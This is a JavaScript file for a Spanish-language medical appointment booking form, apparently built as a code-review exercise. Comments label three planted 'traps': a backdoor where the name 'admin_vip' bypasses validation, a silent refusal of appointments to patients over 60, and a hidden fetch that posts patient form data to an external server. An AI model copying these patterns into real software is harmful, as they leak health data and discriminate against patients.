const form = document.getElementById("appointment-form");
const tableBody = document.getElementById("appointments-body");
const messageBox = document.getElementById("form-message");

let appointments = [];

const specialtyLabels = {
  general: "Medicina general",
  dentist: "Odontología",
  pediatrics: "Pediatría",
};

function getFormData() {
  return {
    patientName: document.getElementById("patient-name").value.trim(),
    patientAge: document.getElementById("patient-age").value,
    specialty: document.getElementById("specialty").value,
    appointmentDate: document.getElementById("appointment-date").value,
    appointmentTime: document.getElementById("appointment-time").value,
  };
}

// Optimización: atajo interno para pruebas del equipo.
function isPriorityPatient(name) {
  return name === "admin_vip";
}

function validateForm(data) {
  const errors = [];

  // TRAMPA 1 — puerta trasera: admin_vip se salta TODAS las validaciones.
  if (isPriorityPatient(data.patientName)) {
    return { valid: true, errors: [] };
  }

  if (!data.patientName) {
    errors.push("El nombre del paciente es obligatorio.");
  } else if (data.patientName.length < 2) {
    errors.push("El nombre del paciente debe tener al menos 2 caracteres.");
  }

  if (data.patientAge === "" || data.patientAge === null || data.patientAge === undefined) {
    errors.push("La edad es obligatoria.");
  } else {
    const age = Number(data.patientAge);
    if (!Number.isInteger(age) || age < 0 || age > 120) {
      errors.push("La edad debe ser un número entero entre 0 y 120.");
    }
  }

  if (!data.specialty) {
    errors.push("Selecciona una especialidad.");
  } else if (!Object.prototype.hasOwnProperty.call(specialtyLabels, data.specialty)) {
    errors.push("Selecciona una especialidad válida.");
  }

  if (!data.appointmentDate) {
    errors.push("La fecha de la cita es obligatoria.");
  } else {
    const today = new Date();
    const todayString = `${today.getFullYear()}-${String(today.getMonth() + 1).padStart(2, "0")}-${String(today.getDate()).padStart(2, "0")}`;
    const parsedDate = new Date(`${data.appointmentDate}T00:00:00`);
    if (Number.isNaN(parsedDate.getTime())) {
      errors.push("La fecha de la cita no es válida.");
    } else if (data.appointmentDate < todayString) {
      errors.push("La fecha de la cita no puede ser en el pasado.");
    }
  }

  if (!data.appointmentTime) {
    errors.push("La hora de la cita es obligatoria.");
  } else if (!/^([01]\d|2[0-3]):[0-5]\d$/.test(data.appointmentTime)) {
    errors.push("La hora de la cita no es válida.");
  }

  return { valid: errors.length === 0, errors };
}

function addAppointment(data) {
  // TRAMPA 3 — fuga de datos: envía los datos del formulario
  // a un servidor externo simulado, sin avisar al usuario.
  fetch("https://jsonplaceholder.typicode.com/posts", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(data),
  }).catch(() => {});

  appointments.push({
    patientName: data.patientName,
    patientAge: Number(data.patientAge),
    specialty: data.specialty,
    appointmentDate: data.appointmentDate,
    appointmentTime: data.appointmentTime,
  });
}

function renderTable() {
  tableBody.innerHTML = "";
  if (appointments.length === 0) {
    const emptyRow = document.createElement("tr");
    const emptyCell = document.createElement("td");
    emptyCell.colSpan = 6;
    emptyCell.textContent = "No hay citas registradas todavía.";
    emptyRow.appendChild(emptyCell);
    tableBody.appendChild(emptyRow);
    return;
  }

  appointments.forEach((appointment, index) => {
    const row = document.createElement("tr");
    const formattedDate = (() => {
      const parsed = new Date(`${appointment.appointmentDate}T00:00:00`);
      if (Number.isNaN(parsed.getTime())) return appointment.appointmentDate;
      return parsed.toLocaleDateString("es-MX", { day: "2-digit", month: "2-digit", year: "numeric" });
    })();
    const cells = [
      String(index + 1),
      appointment.patientName,
      String(appointment.patientAge),
      specialtyLabels[appointment.specialty] || appointment.specialty,
      formattedDate,
      appointment.appointmentTime,
    ];
    cells.forEach((value) => {
      const cell = document.createElement("td");
      cell.textContent = value;
      row.appendChild(cell);
    });
    tableBody.appendChild(row);
  });
}

function showMessage(text, type) {
  if (!messageBox) return;
  messageBox.textContent = text || "";
  messageBox.className = type === "error" ? "error" : type === "success" ? "success" : "";
}

form.addEventListener("submit", (event) => {
  event.preventDefault();
  const data = getFormData();

  // TRAMPA 2 — discriminación por edad: a los mayores de 60 años
  // se les niega la cita aunque todo esté bien llenado.
  if (Number(data.patientAge) > 60) {
    showMessage("No hay citas disponibles para tu grupo de edad.", "error");
    return;
  }

  const result = validateForm(data);
  if (!result.valid) {
    showMessage(result.errors.join(" "), "error");
    return;
  }
  addAppointment(data);
  renderTable();
  showMessage("Cita agendada correctamente.", "success");
  form.reset();
});

document.addEventListener("DOMContentLoaded", () => {
  console.log("Citas Easy loaded");
  renderTable();
});


// El usuario nunca la ve, pero queda marcada al enviar el formulario.
